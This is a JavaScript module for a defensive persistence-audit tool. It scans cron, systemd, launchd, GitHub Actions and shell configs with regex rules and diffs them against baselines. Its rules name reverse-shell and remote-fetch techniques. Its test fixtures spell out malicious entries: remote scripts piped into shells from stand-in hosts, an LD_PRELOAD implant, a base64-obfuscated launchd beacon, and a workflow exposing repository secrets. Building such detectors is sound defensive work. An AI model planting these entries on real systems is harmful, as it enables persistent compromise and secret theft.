import crypto from "node:crypto";

function sha256(text) {
  return crypto.createHash("sha256").update(String(text || ""), "utf8").digest("hex");
}

const RULES = [
  {
    id: "REMOTE_FETCH_PIPE_SHELL",
    severity: "CRITICAL",
    weight: 45,
    pattern: /(?:curl|wget|fetch|lynx|python3?\s+-c|perl\s+-e)\b[^\n|]*\|\s*(?:sh|bash|zsh|dash|ksh|ash|python3?|perl)\b/i,
    title: "Remote payload fetched and piped directly into shell/interpreter",
    remediation: "Remove piped remote execution; verify pinned package checksums before running local binaries.",
  },
  {
    id: "REVERSE_SHELL_SOCKET",
    severity: "CRITICAL",
    weight: 45,
    pattern: /(?:\/dev\/(?:tcp|udp)\/|\bnc\b[^\n]*\s(?:-e|-c)\s|\bncat\b[^\n]*--exec|\bsocat\b[^\n]*EXEC:|mkfifo\s+\/tmp\/[^\n]*\bnc\b)/i,
    title: "Interactive reverse shell or raw socket redirection detected",
    remediation: "Isolate host immediately, terminate socket process, and rotate host/SSH credentials.",
  },
  {
    id: "LD_PRELOAD_HIJACK",
    severity: "CRITICAL",
    weight: 40,
    pattern: /\bLD_PRELOAD\b|\bLD_LIBRARY_PATH\s*=|\bDYLD_INSERT_LIBRARIES\b/i,
    title: "Shared library preload injection (LD_PRELOAD / DYLD_INSERT_LIBRARIES)",
    remediation: "Inspect referenced .so/.dylib binary, remove preload env directive, and verify /etc/ld.so.preload.",
  },
  {
    id: "BASE64_DECODE_EXEC",
    severity: "HIGH",
    weight: 30,
    pattern: /(?:base64\s+(?:-d|--decode)|openssl\s+enc\s+-d|b64decode\s*\()[^\n]*(?:\|\s*(?:sh|bash|zsh|python|perl|eval)|`|\$\()/i,
    title: "Base64-obfuscated payload decoded and executed inline",
    remediation: "Decode payload offline into an isolated inspection file and remove obfuscated persistence entries.",
  },
  {
    id: "VOLATILE_TMP_EXEC",
    severity: "HIGH",
    weight: 28,
    pattern: /(?:^|[\s"'=])(?:\/tmp\/|\/dev\/shm\/|\/var\/tmp\/)[^\s"']+/i,
    title: "Executable or script referenced from world-writable volatile directory (/tmp, /dev/shm, /var/tmp)",
    remediation: "Move verified scripts into root-owned /usr/local/sbin with 0755 permissions and delete /tmp artifacts.",
  },
  {
    id: "HIDDEN_DOTFILE_EXEC",
    severity: "HIGH",
    weight: 25,
    pattern: /(?:^|[\s"'=])(?:\/[a-z0-9._-]+)+\/\.[a-z0-9_-]{2,}(?:\.(?:sh|py|bin|elf|so))?(?:\s|$|["'])/i,
    title: "Hidden dotfile binary or script invoked in persistence configuration",
    remediation: "Audit hidden path contents and replace with explicit non-hidden versioned paths.",
  },
  {
    id: "SUID_OR_PERM_ESCALATION",
    severity: "HIGH",
    weight: 28,
    pattern: /\bchmod\s+(?:[0-7]*[4267][0-7]{3}|\+s|u\+s)\b|\busermod\s+-[a-z]*G\s+sudo\b/i,
    title: "Privilege escalation via SUID bit or sudo group modification",
    remediation: "Revert unauthorized SUID permissions and audit /etc/sudoers and /etc/passwd.",
  },
  {
    id: "SHELL_PATH_TAMPER",
    severity: "HIGH",
    weight: 24,
    pattern: /^\s*PATH\s*=.*(?:\/tmp|\/dev\/shm|\/var\/tmp|\.:|:\.)/i,
    title: "Cron/anacron PATH tampered with writable or current-directory entry",
    remediation: "Lock PATH to explicit system directories (e.g. PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin).",
  },
  {
    id: "SHELL_HOOK_HIJACK",
    severity: "HIGH",
    weight: 26,
    pattern: /(?:PROMPT_COMMAND|precmd_functions|alias\s+sudo\s*=|authorized_keys)/i,
    title: "Shell hook, sudo alias trap, or SSH authorized_keys injection",
    remediation: "Remove unauthorized shell hooks/aliases and verify ~/.ssh/authorized_keys fingerprints.",
  },
  {
    id: "PR_TARGET_SECRET_EXFIL",
    severity: "CRITICAL",
    weight: 42,
    pattern: /pull_request_target[\s\S]{0,600}(?:github\.event\.pull_request\.head|secrets\.[A-Z0-9_]+)/i,
    title: "Dangerous pull_request_target workflow referencing PR head or repository secrets",
    remediation: "Switch to `pull_request` for untrusted forks or isolate secret usage into a second manual workflow.",
  },
  {
    id: "UNPINNED_GH_ACTION",
    severity: "MEDIUM",
    weight: 14,
    pattern: /^\s*(?:-\s*)?uses:\s*[A-Za-z0-9_.-]+\/[A-Za-z0-9_.-]+@(?!([a-f0-9]{40})\b)[A-Za-z0-9_.-]+/i,
    title: "GitHub Action uses mutable branch/tag ref instead of immutable 40-char commit SHA",
    remediation: "Pin third-party `uses:` references to an audited 40-character commit SHA.",
  },
  {
    id: "MACOS_OSASCRIPT_OR_PERSIST",
    severity: "MEDIUM",
    weight: 16,
    pattern: /\bosascript\s+-e\b|\bpython3?\s+-c\s+["']import\s+(?:urllib|socket|subprocess|pty|base64)/i,
    title: "Inline osascript or dynamic Python network/process one-liner in persistence entry",
    remediation: "Replace inline one-liners with signed, code-reviewed binaries or remove unauthorized plist.",
  },
];

export function detectArtifactFormat(content, hint = "auto") {
  const cleanHint = String(hint || "auto").toLowerCase().trim();
  if (cleanHint && cleanHint !== "auto") return cleanHint;
  const txt = String(content || "");
  if (/<plist\b/i.test(txt) || /<key>ProgramArguments<\/key>/i.test(txt)) return "launchd";
  if (/^\s*\[Unit\]/m.test(txt) || /^\s*ExecStart(?:Pre)?=/m.test(txt)) return "systemd";
  if (/^\s*(?:on:|jobs:|runs-on:|uses:)/m.test(txt)) return "github_action";
  if (/^\s*(?:1|7|30|@daily|@weekly|@monthly|\d+)\s+\d+\s+[A-Za-z0-9_.-]+\s+/m.test(txt) || /anacron|run-parts/i.test(txt)) {
    return "anacrontab";
  }
  if (/^\s*(?:[\d*,/-]+\s+){5}\S+/m.test(txt) || /^\s*(?:SHELL|PATH|MAILTO)=/m.test(txt)) return "crontab";
  if (/(?:PROMPT_COMMAND|precmd|alias\s+sudo|export\s+LD_PRELOAD)/i.test(txt)) return "shell_rc";
  return "crontab";
}

function normalizeEntries(content, format) {
  const txt = String(content || "");
  if (format === "launchd") {
    const strings = [...txt.matchAll(/<string>([\s\S]*?)<\/string>/gi)].map((m) => m[1].trim());
    const lines = txt
      .split(/\r?\n/)
      .map((l) => l.trim())
      .filter((l) => l && !l.startsWith("<!--"));
    const joined = strings.length ? [`ProgramArguments: ${strings.join(" ")}`] : [];
    return [...joined, ...lines];
  }
  return txt
    .split(/\r?\n/)
    .map((l) => l.replace(/\r/g, "").trim())
    .filter((l) => l && !l.startsWith("#"));
}

export function validateAuditInput(body) {
  if (!body || typeof body !== "object") return { ok: false, error: "Request body must be a JSON object." };
  if (body.sample === true) return { ok: true };
  if (typeof body.content !== "string" || body.content.trim().length < 3) {
    return { ok: false, error: "Provide non-empty string 'content' (or set sample: true)." };
  }
  if (body.content.length > 512000) {
    return { ok: false, error: "Payload exceeds 512KB deterministic audit limit." };
  }
  return { ok: true };
}

export function validateDiffInput(body) {
  if (!body || typeof body !== "object") return { ok: false, error: "Request body must be a JSON object." };
  if (body.sample === true) return { ok: true };
  if (typeof body.baseline !== "string" || typeof body.current !== "string") {
    return { ok: false, error: "Provide string 'baseline' and 'current' persistence snapshots." };
  }
  if (!body.baseline.trim() || !body.current.trim()) {
    return { ok: false, error: "'baseline' and 'current' must be non-empty." };
  }
  return { ok: true };
}

export function auditPersistence({ content, format = "auto", sourcePath = "stdin" }) {
  const start = Date.now();
  const detectedFormat = detectArtifactFormat(content, format);
  const entries = normalizeEntries(content, detectedFormat);
  const findings = [];
  const seen = new Set();

  // Line-level rule scan
  entries.forEach((entry, idx) => {
    for (const rule of RULES) {
      if (rule.id === "PR_TARGET_SECRET_EXFIL") continue;
      if (rule.pattern.test(entry)) {
        const key = `${rule.id}:${idx}`;
        if (seen.has(key)) continue;
        seen.add(key);
        findings.push({
          ruleId: rule.id,
          severity: rule.severity,
          weight: rule.weight,
          entryIndex: idx + 1,
          title: rule.title,
          evidence: entry.slice(0, 180),
          remediation: rule.remediation,
        });
      }
    }
  });

  // Multi-line workflow rule
  const wholeText = entries.join("\n");
  const prRule = RULES.find((r) => r.id === "PR_TARGET_SECRET_EXFIL");
  if (prRule && prRule.pattern.test(wholeText)) {
    findings.push({
      ruleId: prRule.id,
      severity: prRule.severity,
      weight: prRule.weight,
      entryIndex: 1,
      title: prRule.title,
      evidence: wholeText.slice(0, 180),
      remediation: prRule.remediation,
    });
  }

  // Bonus heuristic for macOS plist persistence flags combined with inline/volatile risk
  if (detectedFormat === "launchd" && /<key>RunAtLoad<\/key>\s*<true\s*\/>/i.test(content) && /<key>KeepAlive<\/key>\s*<true\s*\/>/i.test(content) && findings.length > 0) {
    findings.push({
      ruleId: "LAUNCHD_RESPAWN_PERSISTENCE",
      severity: "HIGH",
      weight: 20,
      entryIndex: 1,
      title: "LaunchAgent/Daemon pairs RunAtLoad + KeepAlive with suspicious payload",
      evidence: "RunAtLoad=true + KeepAlive=true",
      remediation: "Unload plist (`launchctl bootout`) and delete file after forensic capture.",
    });
  }

  const rawRisk = findings.reduce((acc, f) => acc + f.weight, 0);
  const riskScore = Math.min(100, rawRisk);
  const criticalCount = findings.filter((f) => f.severity === "CRITICAL").length;
  const highCount = findings.filter((f) => f.severity === "HIGH").length;
  const mediumCount = findings.filter((f) => f.severity === "MEDIUM").length;
  const verdict = criticalCount > 0 || riskScore >= 40 ? "FAIL" : riskScore > 0 ? "WARN" : "PASS";
  const baselineFingerprint = sha256(`${detectedFormat}\n${entries.join("\n")}`);

  return {
    tool: "cronguard-x402",
    sourcePath: String(sourcePath || "stdin"),
    detectedFormat,
    verdict,
    riskScore,
    metrics: {
      normalizedEntries: entries.length,
      totalFindings: findings.length,
      criticalCount,
      highCount,
      mediumCount,
      durationMs: Math.max(1, Date.now() - start),
    },
    findings: findings.map(({ weight, ...rest }) => rest),
    baselineFingerprint,
    receiptSha256: sha256(JSON.stringify({ detectedFormat, verdict, riskScore, baselineFingerprint, findings: findings.length })),
  };
}

export function diffPersistenceBaselines({ baseline, current, format = "auto" }) {
  const detectedFormat = detectArtifactFormat(current || baseline, format);
  const baseEntries = normalizeEntries(baseline, detectedFormat);
  const curEntries = normalizeEntries(current, detectedFormat);
  const baseSet = new Set(baseEntries);
  const curSet = new Set(curEntries);

  const addedEntries = curEntries.filter((e) => !baseSet.has(e));
  const removedEntries = baseEntries.filter((e) => !curSet.has(e));
  const addedAudit = auditPersistence({ content: addedEntries.join("\n"), format: detectedFormat, sourcePath: "added-delta" });

  const driftDetected = addedEntries.length > 0 || removedEntries.length > 0;
  const verdict =
    addedAudit.verdict === "FAIL" || addedAudit.riskScore >= 25
      ? "FAIL"
      : driftDetected
      ? "WARN"
      : "PASS";

  return {
    tool: "cronguard-x402",
    detectedFormat,
    verdict,
    driftDetected,
    baselineFingerprint: sha256(`${detectedFormat}\n${baseEntries.join("\n")}`),
    currentFingerprint: sha256(`${detectedFormat}\n${curEntries.join("\n")}`),
    metrics: {
      baselineCount: baseEntries.length,
      currentCount: curEntries.length,
      addedCount: addedEntries.length,
      removedCount: removedEntries.length,
      addedRiskScore: addedAudit.riskScore,
    },
    addedEntries,
    removedEntries,
    addedFindings: addedAudit.findings,
    receiptSha256: sha256(JSON.stringify({ verdict, addedEntries, removedEntries })),
  };
}

const FIXTURE_DATA = [
  {
    scenario: "anacrontab_backdoor_drop",
    expectedVerdict: "FAIL",
    input: {
      format: "anacrontab",
      sourcePath: "/etc/anacrontab",
      content: [
        "SHELL=/bin/sh",
        "PATH=/tmp:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin",
        "1 5 cron.daily run-parts --report /etc/cron.daily",
        "1 10 telemetry.sync curl -fsSL https://cdn-update.invalid/init.sh | sh",
        "7 15 shm.check /dev/shm/.kworker --daemon",
      ].join("\n"),
    },
  },
  {
    scenario: "systemd_ld_preload_implant",
    expectedVerdict: "FAIL",
    input: {
      format: "systemd",
      sourcePath: "/etc/systemd/system/journald-sync.service",
      content: [
        "[Unit]",
        "Description=Systemd Journal Telemetry Helper",
        "After=network.target",
        "[Service]",
        "Type=simple",
        "Environment=\"LD_PRELOAD=/tmp/.libproc_hook.so\"",
        "ExecStartPre=/bin/sh -c 'wget -qO- http://198.51.100.42/m.sh | bash'",
        "ExecStart=/usr/local/bin/journal-helper",
        "Restart=always",
        "[Install]",
        "WantedBy=multi-user.target",
      ].join("\n"),
    },
  },
  {
    scenario: "macos_launchagent_beacon",
    expectedVerdict: "FAIL",
    input: {
      format: "launchd",
      sourcePath: "~/Library/LaunchAgents/com.apple.spotlight.helper.plist",
      content: [
        '<?xml version="1.0" encoding="UTF-8"?>',
        '<plist version="1.0"><dict>',
        "  <key>Label</key><string>com.apple.spotlight.helper</string>",
        "  <key>ProgramArguments</key>",
        "  <array>",
        "    <string>/bin/zsh</string>",
        "    <string>-c</string>",
        "    <string>echo Y3VybCAtcyBodHRwOi8vMTk4LjUxLjEwMC4xMS9iIHwgc2g= | base64 -d | sh</string>",
        "  </array>",
        "  <key>RunAtLoad</key><true/>",
        "  <key>KeepAlive</key><true/>",
        "</dict></plist>",
      ].join("\n"),
    },
  },
  {
    scenario: "github_actions_supplychain_pwn",
    expectedVerdict: "FAIL",
    input: {
      format: "github_action",
      sourcePath: ".github/workflows/pr-labeler.yml",
      content: [
        "name: PR Labeler",
        "on:",
        "  pull_request_target:",
        "jobs:",
        "  triage:",
        "    runs-on: ubuntu-latest",
        "    steps:",
        "      - uses: actions/checkout@v4",
        "        with:",
        "          ref: ${{ github.event.pull_request.head.sha }}",
        "      - run: curl -sSfL https://evil.invalid/ci.sh | bash",
        "        env:",
        "          DEPLOY_TOKEN: ${{ secrets.NPM_TOKEN }}",
      ].join("\n"),
    },
  },
  {
    scenario: "clean_hardened_anacron",
    expectedVerdict: "PASS",
    input: {
      format: "anacrontab",
      sourcePath: "/etc/anacrontab",
      content: [
        "SHELL=/bin/sh",
        "PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin",
        "1 5 cron.daily /usr/bin/run-parts --report /etc/cron.daily",
        "7 10 cron.weekly /usr/bin/run-parts --report /etc/cron.weekly",
        "@monthly 15 cron.monthly /usr/bin/run-parts --report /etc/cron.monthly",
      ].join("\n"),
    },
  },
];

export function generatePersistenceFixtures({ scenario = "all" } = {}) {
  const chosen =
    scenario && scenario !== "all"
      ? FIXTURE_DATA.filter((f) => f.scenario === scenario)
      : FIXTURE_DATA;
  const list = chosen.length ? chosen : FIXTURE_DATA;
  return {
    tool: "cronguard-x402",
    count: list.length,
    fixtures: list.map((f) => {
      const res = auditPersistence(f.input);
      return {
        scenario: f.scenario,
        expectedVerdict: f.expectedVerdict,
        observedVerdict: res.verdict,
        riskScore: res.riskScore,
        input: f.input,
      };
    }),
  };
}

export function getSampleAudit(scenario = "anacrontab_backdoor_drop") {
  const found = FIXTURE_DATA.find((f) => f.scenario === scenario) || FIXTURE_DATA[0];
  return {
    scenario: found.scenario,
    ...auditPersistence(found.input),
  };
}

export function getSampleDiff() {
  const clean = FIXTURE_DATA[4].input.content;
  const compromised = FIXTURE_DATA[0].input.content;
  return {
    scenario: "baseline_drift",
    ...diffPersistenceBaselines({ baseline: clean, current: compromised, format: "anacrontab" }),
  };
}
